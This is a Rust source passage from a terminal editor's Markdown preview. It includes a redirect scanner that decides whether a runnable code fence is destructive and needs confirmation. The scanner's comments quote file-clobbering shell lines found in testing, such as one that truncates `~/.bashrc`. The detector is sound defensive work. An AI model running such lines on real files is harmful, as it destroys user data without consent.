enum RedirectScan {
    Found,
    Clean,
    /// The block ended inside a quote, so nothing after the opening quote
    /// was looked at.
    Unterminated,
}

/// Whether `prev` ends a shell word, so a `#` immediately after it opens a
/// comment rather than sitting mid-token.
///
/// Whitespace is the obvious case. The operators matter too, and getting
/// this wrong the other way was a real over-flag: `echo a|#x > /tmp/y` was
/// scored destructive because `|` is not whitespace, while every shell reads
/// `#x > /tmp/y` there as a comment and writes nothing.
///
/// Every member was probed against `sh` with a positive control in the same
/// run (the same line with the `#` removed, which does write):
///
/// | line | writes? |
/// |---|---|
/// | `echo a\|#x > out`, `echo a;#x > out`, `echo a &#x > out` | no |
/// | `(#x > out)`, `echo a)#x > out` | no |
/// | `echo a=#x > out`, `echo a-#x > out` | **yes** |
///
/// `=` and `-` are deliberately absent: they do not end a word, and
/// admitting them would blank a redirect the shell really performs.
///
/// `<` and `>` are absent too, for a different reason. A `#` straight after
/// a redirect operator is not a comment with clean semantics: `sh` answers
/// `echo a >#x` and `cat <#x > out` with `Syntax error: end of file
/// unexpected`, because the redirect is left with no target. Neither writes,
/// but neither runs either, so there is no behaviour to match and nothing is
/// gained by claiming one.
///
/// This list only ever grows on evidence, because every addition moves the
/// matcher toward calling a destructive block calm.
fn ends_a_word(prev: u8) -> bool {
    prev.is_ascii_whitespace() || matches!(prev, b'|' | b';' | b'&' | b'(' | b')')
}

/// One pass of [`has_write_redirect`] over a whole block; `quotes` says
/// whether `'` and `"` open a string or are ordinary bytes.
fn redirect_scan(code: &str, quotes: bool) -> RedirectScan {
    let b = code.as_bytes();
    let mut quote: Option<u8> = None;
    // The last byte that the shell would see BEFORE the current one, with a
    // `\`-continuation and the newline it swallows skipped over: a
    // continuation joins the two physical lines, so what precedes the join
    // is what decides whether a `#` after it opens a comment. Start of input
    // counts as whitespace, so a leading `#` is a comment.
    //
    // This is the whole reason the flag is not simply "a continuation just
    // happened". `echo a\` + `#x > /tmp/y` joins to `echo a#x > …`, where the
    // `#` is mid-word and all three of sh, bash and zsh write the file;
    // `echo a \` + `#x > /tmp/y` joins to `echo a #x > …`, where it is a real
    // comment and none of them write. The two differ only by that space.
    let mut prev = b' ';
    let mut i = 0;
    while i < b.len() {
        let c = b[i];
        match quote {
            Some(q) if c == q => quote = None,
            Some(b'"') if c == b'\\' => i += 1,
            Some(_) => {}
            None => match c {
                b'\\' => {
                    // Skip the escaped byte, and leave `prev` alone: across a
                    // continuation the shell sees the byte before the
                    // backslash, not the backslash or the newline.
                    i += 2;
                    continue;
                }
                b'\'' | b'"' if quotes => quote = Some(c),
                // A `#` starts a comment only when quotes are being
                // honoured: the quote-blind rescan runs because a string
                // was left open, and a `#` inside that string is text. And
                // never immediately after a line continuation, where the
                // joined word puts the `#` mid-token.
                b'#' if quotes && ends_a_word(prev) => {
                    // A comment runs to the end of its line; the block goes on.
                    while i < b.len() && b[i] != b'\n' {
                        i += 1;
                    }
                    continue;
                }
                b'>' => {
                    let prev = if i > 0 { b[i - 1] } else { b' ' };
                    if prev != b'-' && prev != b'=' {
                        // Where the target search starts if this is a
                        // single `>`. A dup is spelled with ONE: zsh parses
                        // `>>&` as append-both-streams-to-file, so
                        // `echo appended >>&2` APPENDS to a file named
                        // `./2` (measured under `setopt NO_MULTIOS`, while
                        // `>&2` on the same fixture left it alone). sh,
                        // bash and dash reject the form outright, so this
                        // is zsh-only and append rather than truncate, but
                        // the direction is the dangerous one.
                        let single = i + 1;
                        let mut j = single;
                        while j < b.len() && b[j] == b'>' {
                            j += 1;
                        }
                        // A descriptor dup is `>&N` or `>&-`, and the `&`
                        // binds TIGHTLY: it is checked before whitespace is
                        // skipped, and only a digit or `-` may follow it.
                        //
                        // Exempting every `&`-prefixed target was wrong in
                        // the direction that matters. `>&` is bash and zsh's
                        // synonym for `&>`, so `echo '' >& ~/.bashrc`
                        // TRUNCATES the file, and it was classified calm.
                        // Measured: an 18-byte file went to 1 byte under
                        // bash, while the `echo a >&2` control left its file
                        // untouched. dash refuses it ("Bad fd number"), but
                        // croft's terminal is the user's shell, and on the
                        // two shells most people have it writes.
                        // And the digits must run to a WORD BOUNDARY.
                        // Checking only the byte after `&` left the same
                        // defect one byte along: `echo overwritten >&2x`
                        // writes the file `./2x` (measured: a 17-byte file
                        // became 12 bytes reading "overwritten") while
                        // `>&2` followed by anything non-word is a real dup.
                        let dup = j == single && b.get(j) == Some(&b'&') && {
                            let mut k = j + 1;
                            if b.get(k) == Some(&b'-') {
                                k += 1;
                            } else {
                                while k < b.len() && b[k].is_ascii_digit() {
                                    k += 1;
                                }
                            }
                            // At least one digit or a `-`, then nothing that
                            // could continue the word.
                            // `ends_a_word` rather than a second spelling
                            // of it a few lines away. The two lists differed
                            // by `(`, which no shell distinguishes here
                            // (`>&2(` is a parse error everywhere), but two
                            // spellings of one idea invite a wrong
                            // unification later.
                            k > j + 1 && b.get(k).is_none_or(|n| ends_a_word(*n))
                        };
                        while j < b.len() && b[j].is_ascii_whitespace() {
                            j += 1;
                        }
                        let target = &code[j..];
                        let dev_null = target.strip_prefix("/dev/null").is_some_and(|rest| {
                            rest.is_empty()
                                || rest.starts_with(|r: char| {
                                    r.is_ascii_whitespace() || ";&|)".contains(r)
                                })
                        });
                        if !(dup || dev_null) {
                            return RedirectScan::Found;
                        }
                    }
                }
                _ => {}
            },
        }
        prev = c;
        i += 1;
    }
    if quote.is_some() {
        RedirectScan::Unterminated
    } else {
        RedirectScan::Clean
    }
}

/// One local image block in a rendered preview (#176).
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct MdImage {
    /// Index of the first reserved (blank) line in the built lines.
    pub first_line: usize,
    /// Reserved line count, from the image's aspect at build time.
    pub rows: u16,
    pub path: std::path::PathBuf,
}

/// One link in a rendered preview (#931): its destination as written, and
/// the `(built line, span index)` of every span that draws its text.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct MdLink {
    pub dest: String,
    pub spans: Vec<(usize, usize)>,
}

/// The preview's followable links and heading anchors (#931).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct MdLinks {
    pub links: Vec<MdLink>,
    /// Each heading's GitHub-style slug and SOURCE line, so a `#slug` link
    /// scrolls through the scroll-sync map like any source line.
    pub headings: Vec<(String, usize)>,
}

/// GitHub's heading anchor: lowercased, spaces to hyphens, punctuation
/// other than `-` and `_` dropped.
fn heading_slug(text: &str) -> String {
    let kept = |c: &char| c.is_alphanumeric() || matches!(c, ' ' | '-' | '_');
    let slug = text.to_lowercase().chars().filter(kept).collect::<String>();
    slug.replace(' ', "-")
}

/// The link index [`MarkdownPreview::link_cells`] painted into a cell.
fn link_of(fg: Color) -> Option<usize> {
    match fg {
        Color::Rgb(r, g, b) => Some(usize::from(r) << 16 | usize::from(g) << 8 | usize::from(b)),
        _ => None,
    }
}

/// Convert one highlighted source line into owned spans, filling unstyled
/// gaps with `code_fg` — the theme's code foreground, never the Base16
/// literal, so gaps match the captured tokens around them on every theme.
pub(crate) fn code_line_spans(line: &str, spans: &[HiSpan], code_fg: Color) -> Vec<Span<'static>> {
    let mut out = Vec::new();
    let mut cursor = 0usize;
    for sp in spans {
        let start = sp.range().start.min(line.len());
        let end = sp.range().end.min(line.len());
        if start > cursor {
            out.push(Span::styled(
                line[cursor..start].to_string(),
                Style::default().fg(code_fg),
            ));
        }
        if end > start {
            out.push(Span::styled(line[start..end].to_string(), sp.style));
        }
        cursor = cursor.max(end);
    }
    if cursor < line.len() {
        out.push(Span::styled(
            line[cursor..].to_string(),
            Style::default().fg(code_fg),
        ));
    }
    out
}

/// Screen cells `text` takes in the preview, measured the way the painter
/// advances (#404): a CJK character or an emoji is two, a combining mark
/// none.
fn cells(text: &str) -> usize {
    usize::from(crate::cell_map::CellMap::new(text).width())
}

/// Minimum cell width a shrunken table column keeps before rows fall back to
/// clipping with `…` (#1056).
const MIN_TABLE_COL: usize = 8;

/// One styled run inside a Markdown table cell or rendered table row (#1056).
#[derive(Clone, Debug)]
struct TableSpan {
    text: String,
    style: Style,
    link: Option<usize>,
}

fn push_table_span(out: &mut Vec<TableSpan>, text: &str, style: Style, link: Option<usize>) {
    if text.is_empty() {
        return;
    }
    if let Some(last) = out.last_mut()
        && last.style == style
        && last.link == link
    {
        last.text.push_str(text);
    } else {
        out.push(TableSpan {
            text: text.to_string(),
            style,
            link,
        });
    }
}

/// Fit column widths to `budget` screen cells, trimming the widest columns
/// first down to `min(natural, MIN_TABLE_COL)` so short columns keep their
/// full width while prose columns share the remaining room (#1056).
fn fit_table_widths(natural: &[usize], budget: Option<usize>) -> Vec<usize> {
    let cols = natural.len();
    let mut widths = natural.to_vec();
    let Some(budget) = budget else {
        return widths;
    };
    if cols == 0 {
        return widths;
    }
    let seps = cols.saturating_sub(1) * 3;
    let total = widths.iter().sum::<usize>() + seps;
    if total <= budget {
        return widths;
    }
    let mins: Vec<usize> = natural.iter().map(|&w| w.min(MIN_TABLE_COL)).collect();
    let avail = budget.saturating_sub(seps);
    let min_sum: usize = mins.iter().sum();
    if avail <= min_sum {
        return mins;
    }
    let mut excess = widths.iter().sum::<usize>().saturating_sub(avail);
    while excess > 0 {
        let max_w = widths
            .iter()
            .zip(&mins)
            .filter(|&(w, m)| w > m)
            .map(|(&w, _)| w)
            .max()
            .unwrap_or(0);
        if max_w == 0 {
            break;
        }
        let next_w = widths
            .iter()
            .zip(&mins)
            .filter_map(|(&w, &m)| {
                if w == max_w && w > m {
                    Some(m)
                } else if w < max_w {
                    Some(w)
                } else {
                    None
                }
            })
            .max()
            .unwrap_or(0);
        let count = widths
            .iter()
            .zip(&mins)
            .filter(|&(w, m)| *w == max_w && w > m)
            .count();
        let step = (max_w - next_w).max(1);
        let total_drop = step * count;
        if total_drop <= excess {
            for (w, &m) in widths.iter_mut().zip(&mins) {
                if *w == max_w && *w > m {
                    *w -= step;
                }
            }
            excess -= total_drop;
        } else {
            let each = excess / count;
            let mut rem = excess % count;
            for (w, &m) in widths.iter_mut().zip(&mins) {
                if *w == max_w && *w > m {
                    let d = each + usize::from(rem > 0);
                    *w -= d;
                    rem = rem.saturating_sub(1);
                }
            }
            excess = 0;
        }
    }
    widths
}

/// Word-wrap one table cell's styled spans inside `col_width` screen cells,
/// returning `(spans, cell_width)` per wrapped sub-line (#1056).
fn wrap_cell_spans(
    cell: &[TableSpan],
    natural_width: usize,
    col_width: usize,
) -> Vec<(Vec<TableSpan>, usize)> {
    if col_width == 0 || cell.is_empty() {
        return vec![(Vec::new(), 0)];
    }
    if natural_width <= col_width {
        return vec![(cell.to_vec(), natural_width)];
    }

    struct Unit<'a> {
        g: &'a str,
        w: usize,
        style: Style,
        link: Option<usize>,
    }
    enum Token<'a> {
        Gap(Unit<'a>),
        Word(Vec<Unit<'a>>),
    }

    let mut tokens: Vec<Token<'_>> = Vec::new();
    for span in cell {
        for g in span.text.graphemes(true) {
            if g.chars().all(char::is_whitespace) {
                if !matches!(tokens.last(), Some(Token::Gap(_))) {
                    tokens.push(Token::Gap(Unit {
                        g: " ",
                        w: 1,
                        style: span.style,
                        link: span.link,
                    }));
                }
            } else {
                let unit = Unit {
                    g,
                    w: cells(g),
                    style: span.style,
                    link: span.link,
                };
                match tokens.last_mut() {
                    Some(Token::Word(word)) => word.push(unit),
                    _ => tokens.push(Token::Word(vec![unit])),
                }
            }
        }
    }

    let mut lines: Vec<(Vec<TableSpan>, usize)> = Vec::new();
    let mut cur: Vec<TableSpan> = Vec::new();
    let mut cur_w = 0usize;
    let mut pending_gap: Option<Unit<'_>> = None;

    for token in tokens {
        match token {
            Token::Gap(gap) => {
                if cur_w > 0 && pending_gap.is_none() {
                    pending_gap = Some(gap);
                }
            }
            Token::Word(units) => {
                let word_w: usize = units.iter().map(|u| u.w).sum();
                let gap_w = pending_gap.as_ref().map_or(0, |u| u.w);
                if cur_w > 0 && cur_w + gap_w + word_w <= col_width {
                    if let Some(gap) = pending_gap.take() {
                        push_table_span(&mut cur, gap.g, gap.style, gap.link);
                        cur_w += gap.w;
                    }
                    for u in units {
                        push_table_span(&mut cur, u.g, u.style, u.link);
                    }
                    cur_w += word_w;
                } else {
                    if cur_w > 0 {
                        lines.push((std::mem::take(&mut cur), cur_w));
                        cur_w = 0;
                    }
                    pending_gap = None;
                    if word_w <= col_width {
                        for u in units {
                            push_table_span(&mut cur, u.g, u.style, u.link);
                        }
                        cur_w = word_w;
                    } else {
                        for u in units {
                            if cur_w > 0 && cur_w + u.w > col_width {
                                lines.push((std::mem::take(&mut cur), cur_w));
                                cur_w = 0;
                            }
                            push_table_span(&mut cur, u.g, u.style, u.link);
                            cur_w += u.w;
                        }
                    }
                }
            }
        }
    }
    if !cur.is_empty() || lines.is_empty() {
        lines.push((cur, cur_w));
    }
    lines
}

/// Clip a rendered table row to `max_width` screen cells with a trailing `…`
/// when even minimum column widths exceed the pane width (#1056).
fn clip_table_spans(
    spans: Vec<TableSpan>,
    max_width: usize,
    ellipsis_style: Style,
) -> Vec<TableSpan> {
    let total: usize = spans.iter().map(|s| cells(&s.text)).sum();
    if total <= max_width {
        return spans;
    }
    if max_width == 0 {
        return Vec::new();
    }
    let keep = max_width - 1;
    let mut out: Vec<TableSpan> = Vec::new();
    let mut used = 0usize;
    'outer: for span in spans {
        for g in span.text.graphemes(true) {
            let gw = cells(g);
            if used + gw > keep {
                break 'outer;
            }
            push_table_span(&mut out, g, span.style, span.link);
            used += gw;
        }
    }
    if used < keep {
        push_table_span(&mut out, &" ".repeat(keep - used), ellipsis_style, None);
    }
    push_table_span(&mut out, "\u{2026}", ellipsis_style, None);
    out
}

/// A GitHub alert's icon, title and colour (#1386), as GitHub labels them.
/// The icons are codicons, one cell wide in a Nerd Font like the Problems
/// panel's (an emoji is two and would push the title off its bar), and the
/// colours are the dark-theme status hues `Theme::ui` adapts per theme.
fn alert_label(kind: BlockQuoteKind) -> (char, &'static str, Color) {
    match kind {
        BlockQuoteKind::Note => ('\u{ea74}', "Note", Color::Rgb(0x3b, 0x9e, 0xff)),
        BlockQuoteKind::Tip => ('\u{ea61}', "Tip", Color::Rgb(0x8c, 0xc2, 0x65)),
        BlockQuoteKind::Important => ('\u{eb42}', "Important", Color::Rgb(0xb1, 0x80, 0xd7)),
        BlockQuoteKind::Warning => ('\u{ea6c}', "Warning", Color::Rgb(0xcc, 0xa7, 0x00)),
        BlockQuoteKind::Caution => ('\u{ea87}', "Caution", Color::Rgb(0xf1, 0x4c, 0x4c)),
    }
}

struct Renderer<'r> {
    theme: Theme,
    registry: &'r mut LangRegistry,
    out: Vec<Line<'static>>,
    cur: Vec<Span<'static>>,
    bold: u32,
    italic: u32,
    strike: u32,
    link: u32,
    heading: Option<HeadingLevel>,
    /// Ordered-list counters (`Some(next)`) or bullets (`None`), by depth.
    list_stack: Vec<Option<u64>>,
    /// The open block quotes, outermost first: `Some` for a GitHub alert
    /// (`> [!NOTE]`, #1386), whose bar takes the alert's colour.
    quotes: Vec<Option<BlockQuoteKind>>,
    /// Set at `Item` start, emitted before the item's first content so a
    /// task-list marker can replace the plain bullet.
    pending_marker: Option<String>,
    /// Fence language + accumulated block text while inside a code block.
    code_block: Option<(Option<LangKind>, String)>,
    /// The open fence's info string and SOURCE line range, for the
    /// runnable check (#353).
    code_info: String,
    code_lines: (usize, usize),
    /// The source line of the open block's first code line (#619): after a
    /// fence's opener, or the block's own first line when indented.
    code_first: usize,
    /// `(source line, built row)` of every code line (#619). Exact anchors
    /// inside a block, so interpolation never runs across the captured
    /// output rows a run adds under it.
    code_anchors: Vec<(usize, usize)>,
    runnables: Vec<MdRunnable>,
    /// Captured runs to show under their fences (#354). Empty for a
    /// document nothing has been run from, which is the common case.
    outputs: BlockOutputs,
    /// Rows of styled cell spans while inside a table (row 0 is the header).
    table: Option<Vec<Vec<Vec<TableSpan>>>>,
    /// The open table's per-column alignment from its delimiter row
    /// (`---:`, `:---:`), one entry per column (#861).
    table_aligns: Vec<Alignment>,
    /// Optional preview content width for fitting tables (#1056).
    max_width: Option<usize>,
    /// Set whenever the document contained at least one table (#1056).
    has_tables: bool,
    /// Directory local image paths resolve against (#176); None keeps
    /// every image a placeholder.
    base_dir: Option<std::path::PathBuf>,
    images: Vec<MdImage>,
    /// Set while inside a RESERVED image's tag pair: pulldown-cmark
    /// emits the alt content between Tag::Image and TagEnd::Image, and
    /// letting it through painted the alt text after the reserved rows
    /// (#196 review). Placeholder images keep their alt. Also set inside a
    /// front matter block, whose text the preview hides (#1385).
    suppress_inline: bool,
    /// The links and heading anchors found so far (#931), the link whose
    /// text is being drawn, and the open heading's text for its slug.
    links: MdLinks,
    open_link: Option<usize>,
    heading_text: String,
}

impl Renderer<'_> {
    fn inline_style(&self) -> Style {
        let mut style = Style::default().fg(self.theme.ui(FG));
        if let Some(level) = self.heading {
            style = style.add_modifier(Modifier::BOLD);
            style = match level {
                HeadingLevel::H1 => style
                    .fg(self.theme.accent())
                    .add_modifier(Modifier::UNDERLINED),
                HeadingLevel::H2 => style.fg(self.theme.accent()),
                HeadingLevel::H3 => style.fg(self.theme.ui(FG)),
                _ => style.fg(self.theme.ui(DIM)),
            };
        }
        if self.bold > 0 {
            style = style.add_modifier(Modifier::BOLD);
        }
        if self.italic > 0 {
            style = style.add_modifier(Modifier::ITALIC);
        }
        if self.strike > 0 {
            style = style.add_modifier(Modifier::CROSSED_OUT);
        }
        if self.link > 0 {
            style = style
                .fg(self.theme.accent())
                .add_modifier(Modifier::UNDERLINED);
        }
        // An alert's body is ordinary text, as GitHub draws it; only a
        // plain quote is muted.
        if self.quotes.last().is_some_and(Option::is_none) {
            style = style.fg(self.theme.ui(DIM)).add_modifier(Modifier::ITALIC);
        }
        style
    }

    /// The bars a row inside block quotes starts with, outermost first, each
    /// in its quote's colour (an alert's own, #1386). Inline text gets them
    /// from `begin_content`; code blocks and tables build their rows
    /// themselves and ask here, or their rows would sit outside the callout.
    fn quote_bars(&self) -> Vec<Span<'static>> {
        self.quotes
            .iter()
            .map(|kind| {
                let colour = kind.map_or(DIM, |k| alert_label(k).2);
                Span::styled("\u{258e} ", Style::default().fg(self.theme.ui(colour)))
            })
            .collect()
    }

    /// The block prefix a fresh content line carries: quote bars, then list
    /// indentation, then a pending item marker.
    fn begin_content(&mut self) {
        if !self.cur.is_empty() {
            return;
        }
        let bars = self.quote_bars();
        self.cur.extend(bars);
        if !self.list_stack.is_empty() {
            let depth = self.list_stack.len() - 1;
            self.cur.push(Span::raw("  ".repeat(depth)));
        }
        if let Some(marker) = self.pending_marker.take() {
            self.cur.push(Span::styled(
                marker,
                Style::default().fg(self.theme.accent()),
            ));
        } else if !self.list_stack.is_empty() {
            // A wrapped/continued line inside an item hangs under its text.
            self.cur.push(Span::raw("  "));
        }
    }

    fn push_text(&mut self, text: &str, style: Style) {
        self.push_span(Span::styled(text.to_string(), style));
    }

    /// Push an inline span, recording it on the open link (#931).
    fn push_span(&mut self, span: Span<'static>) {
        self.begin_content();
        if let Some(link) = self.open_link.and_then(|i| self.links.links.get_mut(i)) {
            link.spans.push((self.out.len(), self.cur.len()));
        }
        self.cur.push(span);
    }

    fn flush_line(&mut self) {
        if self.cur.is_empty() {
            return;
        }
        let spans = std::mem::take(&mut self.cur);
        self.out.push(Line::from(spans));
    }

    fn ensure_blank(&mut self) {
        self.flush_line();
        if self.out.last().is_some_and(|l| !l.spans.is_empty()) {
            self.out.push(Line::default());
        }
    }

    fn end_code_block(&mut self) {
        let Some((kind, text)) = self.code_block.take() else {
            return;
        };
        let info = std::mem::take(&mut self.code_info);
        let runnable = runnable_interpreter(&info)
            .filter(|_| !has_control_chars(&text) && !text.trim().is_empty())
            .and_then(|interpreter| {
                let (_, attrs) = split_info(&info);
                // A transcript runs its commands only (#1473), and they
                // are what the destructive check reads.
                let code = fence_code(&info, &text)?;
                Some(MdRunnable {
                    first_line: self.out.len(),
                    lines: self.code_lines,
                    destructive: attrs.contains(&"confirm") || looks_destructive(&code),
                    code,
                    interpreter,
                    cwd_root: attrs.contains(&"cwd=root"),
                    persist: attrs.contains(&"persist"),
                    capture_timeout: attrs
                        .iter()
                        .find_map(|a| a.strip_prefix("timeout=").and_then(|v| v.parse().ok())),
                    kernel_cell: None,
                })
            });
        let bar = Span::styled("\u{258e} ", Style::default().fg(self.theme.accent()));
        // The play glyph replaces the first line's bar (#353): the same
        // width, so the block's text keeps its column.
        let play = Span::styled(
            RUN_GLYPH,
            Style::default()
                .fg(self.theme.accent())
                .add_modifier(Modifier::BOLD),
        );
        let (fr, fg_, fb) = self.theme.syntax().fg;
        let code_fg = Color::Rgb(fr, fg_, fb);
        let highlighted = kind.map(|k| {
            let bytes = text.as_bytes();
            let line_starts = compute_line_starts(bytes);
            highlight_text(self.registry, k, bytes, &line_starts)
        });
        let quote = self.quote_bars();
        for (i, line) in text.lines().enumerate() {
            let mut spans = quote.clone();
            spans.push(bar.clone());
            // The glyph takes the row's first cell, where a click on it is
            // looked for, so inside a quote it stands in for the outer bar.
            if i == 0 && runnable.is_some() {
                spans[0] = play.clone();
            }
            match highlighted.as_ref().and_then(|h| h.get(i)) {
                Some(hi) if !hi.is_empty() => spans.extend(code_line_spans(line, hi, code_fg)),
                _ => spans.push(Span::styled(line.to_string(), Style::default().fg(code_fg))),
            }
            self.code_anchors
                .push((self.code_first + i, self.out.len()));
            self.out.push(Line::from(spans));
        }
        if let Some(r) = runnable {
            self.push_output_box(&bar, &r);
            self.runnables.push(r);
        }
        self.out.push(Line::default());
    }

    /// The captured output of `r`'s last run, under its fence (#354).
    ///
    /// Nothing is emitted when the block has not been run this session,
    /// which is why a document that has never been run renders exactly as
    /// it did before this existed. The rows carry the same bar glyph as the
    /// code above them, so the box reads as belonging to the block rather
    /// than as prose that happens to follow it.
    fn push_output_box(&mut self, bar: &Span<'static>, r: &MdRunnable) {
        let Some(out) = self.outputs.get(&r.lines.0) else {
            return;
        };
        // Inside a quote the box keeps the quote's bars too, like its code.
        let mut lead = self.quote_bars();
        lead.push(bar.clone());
        let row = |rest: Vec<Span<'static>>| Line::from([lead.clone(), rest].concat());
        let dim = Style::default().fg(self.theme.ui(Color::Rgb(0x9a, 0x9a, 0x9a)));
        // The status says which of the three things happened, because they
        // are genuinely different: it finished well, it finished badly, or
        // croft stopped waiting while it kept running.
        let status = if out.timed_out {
            Span::styled(
                " still running".to_string(),
                Style::default().fg(self.theme.ui(Color::Rgb(0xff, 0xd7, 0x4a))),
            )
        } else {
            match out.exit {
                Some(0) | None => Span::styled(" ok".to_string(), dim),
                Some(code) => Span::styled(
                    format!(" exit {code}"),
                    Style::default()
                        .fg(self.theme.ui(Color::Rgb(0xff, 0x5f, 0x5f)))
                        .add_modifier(Modifier::BOLD),
                ),
            }
        };
        self.out.push(row(vec![
            Span::styled("Output".to_string(), dim.add_modifier(Modifier::BOLD)),
            status,
        ]));

        let lines: Vec<&str> = out.text.lines().collect();
        // The LAST rows, not the first: a build's interesting part is its
        // end, and the pane still holds the whole thing.
        let skipped = lines.len().saturating_sub(OUTPUT_ROWS);
        if skipped > 0 {
            self.out.push(row(vec![Span::styled(
                format!("… {skipped} earlier line(s)"),
                dim,
            )]));
        }
        let mut style = crate::ansi_text::AnsiStyle::default();
        for line in &lines[skipped..] {
            self.out
                .push(row(output_spans(line, &mut style, self.theme)));
        }
        if out.timed_out {
            self.out.push(row(vec![Span::styled(
                "croft stopped waiting; the block is still running in its pane".to_string(),
                dim,
            )]));
        }
    }

    fn push_table_cell_span(&mut self, text: &str, style: Style) {
        if let Some(rows) = self.table.as_mut()
            && let Some(cell) = rows.last_mut().and_then(|row| row.last_mut())
        {
            push_table_span(cell, text, style, self.open_link);
        }
    }

    fn push_table_line(&mut self, row_spans: Vec<TableSpan>) {
        let row_spans = match self.max_width {
            Some(limit) => {
                clip_table_spans(row_spans, limit, Style::default().fg(self.theme.ui(DIM)))
            }
            None => row_spans,
        };
        let line_idx = self.out.len();
        let mut spans = Vec::with_capacity(row_spans.len());
        for ts in row_spans {
            if let Some(link_idx) = ts.link
                && let Some(link) = self.links.links.get_mut(link_idx)
            {
                link.spans.push((line_idx, spans.len()));
            }
            spans.push(Span::styled(ts.text, ts.style));
        }
        self.out.push(Line::from(spans));
    }

    fn end_table(&mut self) {
        let Some(rows) = self.table.take() else {
            return;
        };
        let aligns = std::mem::take(&mut self.table_aligns);
        if rows.is_empty() {
            return;
        }
        let cols = rows.iter().map(Vec::len).max().unwrap_or(0);
        if cols == 0 {
            return;
        }
        // Widths in screen cells, not characters (#861): the preview paints
        // `食費` across four cells, and padding it as two pushed that row's
        // `│` two columns right of every other row's. Each cell is measured
        // once, for both its column's width and its own wrapping/padding.
        let cell_widths: Vec<Vec<usize>> = rows
            .iter()
            .map(|row| {
                row.iter()
                    .map(|cell| {
                        let plain: String = cell.iter().map(|s| s.text.as_str()).collect();
                        cells(&plain)
                    })
                    .collect()
            })
            .collect();
        let mut natural = vec![0usize; cols];
        for row in &cell_widths {
            for (i, w) in row.iter().enumerate() {
                natural[i] = natural[i].max(*w);
            }
        }
        let quote = self.quote_bars();
        let quote_spans: Vec<TableSpan> = quote
            .iter()
            .map(|s| TableSpan {
                text: s.content.to_string(),
                style: s.style,
                link: None,
            })
            .collect();
        let quote_width: usize = quote_spans.iter().map(|s| cells(&s.text)).sum();
        let table_budget = self.max_width.map(|w| w.saturating_sub(quote_width));
        let widths = fit_table_widths(&natural, table_budget);
        let seam_style = Style::default().fg(self.theme.ui(DIM));
        for (r, row) in rows.iter().enumerate() {
            let base_style = if r == 0 {
                Style::default()
                    .fg(self.theme.ui(FG))
                    .add_modifier(Modifier::BOLD)
            } else {
                Style::default().fg(self.theme.ui(FG))
            };
            // Word-wrap each cell inside its fitted column width (#1056).
            let wrapped_cols: Vec<Vec<(Vec<TableSpan>, usize)>> = (0..cols)
                .map(|i| {
                    let cell = row.get(i).map(Vec::as_slice).unwrap_or(&[]);
                    let nat = cell_widths[r].get(i).copied().unwrap_or(0);
                    wrap_cell_spans(cell, nat, widths[i])
                })
                .collect();
            let row_lines = wrapped_cols.iter().map(Vec::len).max().unwrap_or(1).max(1);
            for sub in 0..row_lines {
                let mut line_spans = quote_spans.clone();
                for (i, &width) in widths.iter().enumerate() {
                    if i > 0 {
                        line_spans.push(TableSpan {
                            text: String::from(" \u{2502} "),
                            style: seam_style,
                            link: None,
                        });
                    }
                    let (sub_spans, used) = wrapped_cols[i]
                        .get(sub)
                        .map(|(s, w)| (s.as_slice(), *w))
                        .unwrap_or((&[], 0));
                    let pad = width.saturating_sub(used);
                    // The delimiter row's colons place the text in its column;
                    // a centred cell's odd cell of slack goes on the right.
                    let (left, right) = match aligns.get(i) {
                        Some(Alignment::Right) => (pad, 0),
                        Some(Alignment::Center) => (pad / 2, pad - pad / 2),
                        Some(Alignment::Left | Alignment::None) | None => (0, pad),
                    };
                    if left > 0 {
                        line_spans.push(TableSpan {
                            text: " ".repeat(left),
                            style: base_style,
                            link: None,
                        });
                    }
                    for sp in sub_spans {
                        let style = if r == 0 {
                            sp.style.add_modifier(Modifier::BOLD)
                        } else {
                            sp.style
                        };
                        line_spans.push(TableSpan {
                            text: sp.text.clone(),
                            style,
                            link: sp.link,
                        });
                    }
                    if right > 0 {
                        line_spans.push(TableSpan {
                            text: " ".repeat(right),
                            style: base_style,
                            link: None,
                        });
                    }
                }
                self.push_table_line(line_spans);
            }
            if r == 0 {
                // Header separator: ─ runs joined by ┼ at each column seam,
                // sized to the fitted column widths (#1056).
                let mut sep = quote_spans.clone();
                for (i, width) in widths.iter().enumerate() {
                    if i > 0 {
                        sep.push(TableSpan {
                            text: String::from("\u{2500}\u{253c}\u{2500}"),
                            style: seam_style,
                            link: None,
                        });
                    }
                    sep.push(TableSpan {
                        text: "\u{2500}".repeat(*width),
                        style: seam_style,
                        link: None,
                    });
                }
                self.push_table_line(sep);
            }
        }
        self.out.push(Line::default());
    }
}

/// Render markdown `text` into styled preview lines.
/// Image-less build: used by tests and any caller with no source
/// directory to resolve pictures against.
#[cfg_attr(not(test), allow(dead_code))]
pub fn render_markdown(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
) -> Vec<Line<'static>> {
    render_markdown_with_images(text, theme, registry, None).0
}

/// Like [`render_markdown`], fitting tables to `max_width` screen cells
/// (#1056).
#[cfg_attr(not(test), allow(dead_code))]
pub fn render_markdown_to_width(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
    max_width: usize,
) -> Vec<Line<'static>> {
    render_markdown_mapped_at_width(
        text,
        theme,
        registry,
        None,
        BlockOutputs::new(),
        Some(max_width),
    )
    .0
}

/// Like [`render_markdown`], resolving local images against `base_dir`
/// into reserved blocks (#176).
pub fn render_markdown_with_images(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
    base_dir: Option<&std::path::Path>,
) -> (Vec<Line<'static>>, Vec<MdImage>) {
    let (lines, images, _) =
        render_markdown_full(text, theme, registry, base_dir, BlockOutputs::new());
    (lines, images)
}

/// Like [`render_markdown_with_images`], fitting tables to `max_width` screen
/// cells when `Some` (#1056) and reporting whether any table was rendered.
pub fn render_markdown_with_images_at_width(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
    base_dir: Option<&std::path::Path>,
    max_width: Option<usize>,
) -> (Vec<Line<'static>>, Vec<MdImage>, bool) {
    let (lines, images, _, _, _, has_tables) = render_markdown_mapped_at_width(
        text,
        theme,
        registry,
        base_dir,
        BlockOutputs::new(),
        max_width,
    );
    (lines, images, has_tables)
}

/// [`render_markdown_with_images`] plus the runnable fences (#353).
pub fn render_markdown_full(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
    base_dir: Option<&std::path::Path>,
    outputs: BlockOutputs,
